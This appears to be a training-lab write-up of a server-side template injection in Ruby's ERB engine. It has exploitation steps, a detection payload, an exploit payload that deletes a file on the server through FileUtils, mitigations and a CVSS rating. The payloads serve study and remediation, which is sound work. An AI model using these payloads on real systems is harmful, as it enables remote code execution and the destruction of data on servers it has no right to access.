# Title: Basic Server-Side Template Injection (SSTI) via ERB Template Evaluation

## Description

The application is vulnerable to **Server-Side Template Injection (SSTI)** in the `message` URL parameter. User-controlled input is rendered directly by the server using the **ERB (Embedded Ruby)** template engine without proper sanitization.

By injecting ERB template expressions into the `message` parameter, an attacker can execute arbitrary Ruby code on the server, leading to remote code execution.

---

## Steps to Exploit

1. Navigate to an out-of-stock product.
2. Intercept the request containing the `message` parameter using Burp Suite.
3. Send the request to Burp Repeater.
4. Test for SSTI using the payload:

   ```
   <%= 7*7 %>
   ```
5. Observe that the server evaluates the expression and returns `49`.
6. Replace the payload with malicious Ruby code to delete the target file.
7. Forward the request and verify that the lab is solved.

---

## Proof of Concept

### Detection Payload

```erb
<%= 7*7 %>
```

**Response:**

```
49
```

### Exploit Payload

```erb
<% require 'fileutils'; FileUtils.rm '/home/carlos/morale.txt' %>
```

![Injected Payload Execution](img/injected_code.png)

Successful exploitation deletes the target file and completes the lab.

![Lab Solved](img/success.png)

---

## Impact

* Arbitrary server-side code execution.
* Ability to read, modify, or delete files on the server.
* Potential compromise of sensitive application data.
* Full server compromise depending on application privileges.
* High risk of complete system takeover.

---

## Mitigation / Remediation

1. Never render untrusted user input directly within server-side templates.
2. Use template engines with sandboxing where possible.
3. Validate and sanitize all user-controlled input.
4. Avoid exposing template syntax to user-controllable parameters.
5. Run the application with the least privileges required.
6. Regularly update template engines and their dependencies.

---

## CVSS Score

**CVSS v3.1 Score:** **9.8 (Critical)**

**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification

**Attack Vector:** Network (Exploitable remotely through a crafted HTTP request)

**Attack Complexity:** Low (Requires only injection of template expressions)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No user interaction required)

**Scope:** Unchanged (Impact remains within the vulnerable application)

**Confidentiality Impact:** High (Allows unauthorized access to sensitive server data)

**Integrity Impact:** High (Enables arbitrary modification or deletion of server files)

**Availability Impact:** High (Can disrupt application functionality or compromise the server)
